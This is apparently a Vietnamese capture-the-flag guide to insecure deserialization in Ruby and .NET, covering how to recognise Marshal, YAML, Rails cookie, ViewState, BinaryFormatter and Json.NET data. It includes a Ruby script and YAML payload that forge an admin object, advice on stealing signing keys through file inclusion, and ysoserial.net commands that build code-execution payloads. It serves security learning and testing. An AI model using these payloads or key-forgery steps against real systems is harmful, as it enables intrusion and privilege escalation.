# Insecure Deserialization với Ruby và .NET

Hai nền tảng này ít gặp trong CTF hơn PHP, Python hay Java, nên trang này tập trung vào việc **nhận ra** chúng và biết đi tìm công cụ, chuỗi gadget nào.

> **Môi trường đã chạy thử:** Ruby 3.4.13 với Psych 5.2.2 (phần Marshal và YAML). Các chuỗi gadget Ruby dựng sẵn, phần Rails và **toàn bộ phần .NET chưa thử**, nội dung dựa theo PayloadsAllTheThings và tài liệu gốc của các công cụ.

## Mục lục

- [Ruby](#ruby)
  - [Marshal](#marshal)
  - [YAML của Ruby](#yaml-của-ruby)
  - [Rails](#rails)
- [.NET](#net)
  - [ViewState](#viewstate)
  - [BinaryFormatter](#binaryformatter)
  - [Json.NET với $type](#jsonnet-với-type)
- [Tham khảo](#tham-khảo)

## Ruby

### Marshal

`Marshal.dump` và `Marshal.load` là bộ tuần tự hoá có sẵn của Ruby. Dữ liệu luôn bắt đầu bằng hai byte `04 08` (phiên bản định dạng 4.8), mã hoá base64 thành `BAh`:

| Base64 bắt đầu bằng | Bên trong là |
|---|---|
| `BAhv` | Một đối tượng |
| `BAh7` | Một Hash, rất hay gặp trong cookie của Rails |
| `BAhJ` | Một chuỗi |
| `BAhb` | Một mảng |

**Sửa dữ liệu:** khai báo lớp cùng tên với server, đặt các biến thực thể (`@ten`) bạn muốn, rồi `Marshal.dump`:

```ruby
require "base64"

class User                       # cùng tên lớp với server
  attr_accessor :name, :admin
end

u = User.new
u.name = "admin"
u.admin = true
puts Base64.strict_encode64(Marshal.dump(u))
```

Kết quả `BAhvOglVc2VyBzoKQG5hbWVJIgphZG1pbgY6BkVUOgtAYWRtaW5U`, server `Marshal.load` ra đối tượng có `admin` là `true` (đã thử). Lớp nằm trong module thì đặt `class User` vào trong `module TenModule ... end` cho trùng tên đầy đủ.

**Chạy mã:** cần một chuỗi gadget dựng từ các lớp có sẵn trong Ruby và RubyGems. Đã có người công bố chuỗi "universal" cho Ruby 2.x đến 3.x (xem phần Tham khảo), nhưng chuỗi này **phụ thuộc phiên bản**: bản Ruby hay RubyGems mới có thể làm nó hỏng. Hãy xác định phiên bản Ruby của server trước, rồi chọn đúng chuỗi cho bản đó (chưa thử).

### YAML của Ruby

| Hàm | Psych 4 trở lên (Ruby 3.1 trở lên) | Psych 3 trở xuống |
|---|---|---|
| `YAML.load` | An toàn, gặp đối tượng là báo `Psych::DisallowedClass` | Dựng được đối tượng bất kỳ (chưa thử) |
| `YAML.unsafe_load` | Dựng được đối tượng bất kỳ | Không có hàm này |
| `YAML.load(..., permitted_classes: [User])` | Chỉ dựng các lớp được liệt kê | |

Payload sửa dữ liệu (đã thử với `unsafe_load` và `permitted_classes` trên Psych 5.2.2):

```yaml
--- !ruby/object:User
name: admin
admin: true
```

Muốn chạy mã qua YAML cũng cần chuỗi gadget giống Marshal, PayloadsAllTheThings có sẵn vài chuỗi theo từng phiên bản (chưa thử).

### Rails

Phần này chưa thử. Rails lưu session trong cookie, được ký hoặc mã hoá bằng `secret_key_base`:

- Cookie chỉ ký (bản cũ) có dạng `DỮ_LIỆU_BASE64--CHỮ_KÝ`. Giải base64 phần đầu ra `BAh7...` nghĩa là session dùng Marshal.
- Cookie mã hoá (Rails 5.2 trở lên) có dạng `DỮ_LIỆU--IV--TAG`, không đọc được nếu không có khoá.
- `secret_key_base` nằm ở `config/secrets.yml` (bản cũ), hoặc `config/master.key` cùng `config/credentials.yml.enc` (Rails 5.2 trở lên), hoặc biến môi trường `SECRET_KEY_BASE`. Đọc được chúng qua LFI là giả được cookie.
- Ứng dụng tạo từ Rails 4.1 trở đi mặc định dùng JSON cho cookie. Chỉ ứng dụng cũ hơn, hoặc cấu hình `cookies_serializer` là `:marshal` hay `:hybrid`, mới giải Marshal. Khi đó giả được cookie là chạy được mã bằng chuỗi gadget Marshal.

## .NET

Toàn bộ phần này **chưa thử**. Công cụ chính là ysoserial.net, chạy trên Windows, mỗi lần chạy in ra một payload.

### ViewState

Trang ASP.NET Web Forms có trường ẩn `__VIEWSTATE` (base64 bắt đầu bằng `/wE`), thường đi kèm `__VIEWSTATEGENERATOR` và `__EVENTVALIDATION`. ViewState được giải tuần tự hoá trên server, và được bảo vệ bằng chữ ký (MAC) dùng khoá trong `machineKey`.

- MAC bị tắt (`enableViewStateMac="false"`): chỉ còn gặp với .NET cũ, từ .NET 4.5.2 không tắt được nữa.
- Lộ `machineKey` trong `web.config` (đọc qua LFI): ký được ViewState độc.

```text
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami > C:\inetpub\wwwroot\x.txt" --generator=GIA_TRI_VIEWSTATEGENERATOR --validationalg="SHA1" --validationkey="VALIDATION_KEY"
```

`GIA_TRI_VIEWSTATEGENERATOR` lấy từ trường ẩn cùng tên trên trang. `validationalg` và `validationkey` lấy từ thẻ `<machineKey>` trong `web.config`.

### BinaryFormatter

`BinaryFormatter` (cùng họ hàng `LosFormatter`, `SoapFormatter`, `NetDataContractSerializer`) giải tuần tự hoá được mọi kiểu dữ liệu. Dữ liệu base64 bắt đầu bằng `AAEAAAD/////`.

```text
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -o base64 -c "cmd /c whoami > C:\inetpub\wwwroot\x.txt"
```

### Json.NET với $type

Json.NET (Newtonsoft.Json) bình thường an toàn. Khi ứng dụng bật `TypeNameHandling` khác `None`, khoá `$type` trong JSON quyết định lớp nào được dựng, và đó là cửa để chạy mã. Dấu hiệu: JSON trả về hay gửi đi có khoá `"$type": "Tên.Lớp, TênAssembly"`.

```text
ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "cmd /c whoami > C:\inetpub\wwwroot\x.txt"
```

## Tham khảo

- [PayloadsAllTheThings: Ruby Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Ruby.md)
- [PayloadsAllTheThings: .NET Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/DotNET.md)
- [vakzz: Universal Deserialisation Gadget for Ruby 2.x-3.x](https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html)
- [elttam: Ruby 2.x Universal RCE Deserialization Gadget Chain](https://www.elttam.com/blog/ruby-deserialization/)
- [ysoserial.net](https://github.com/pwntester/ysoserial.net)
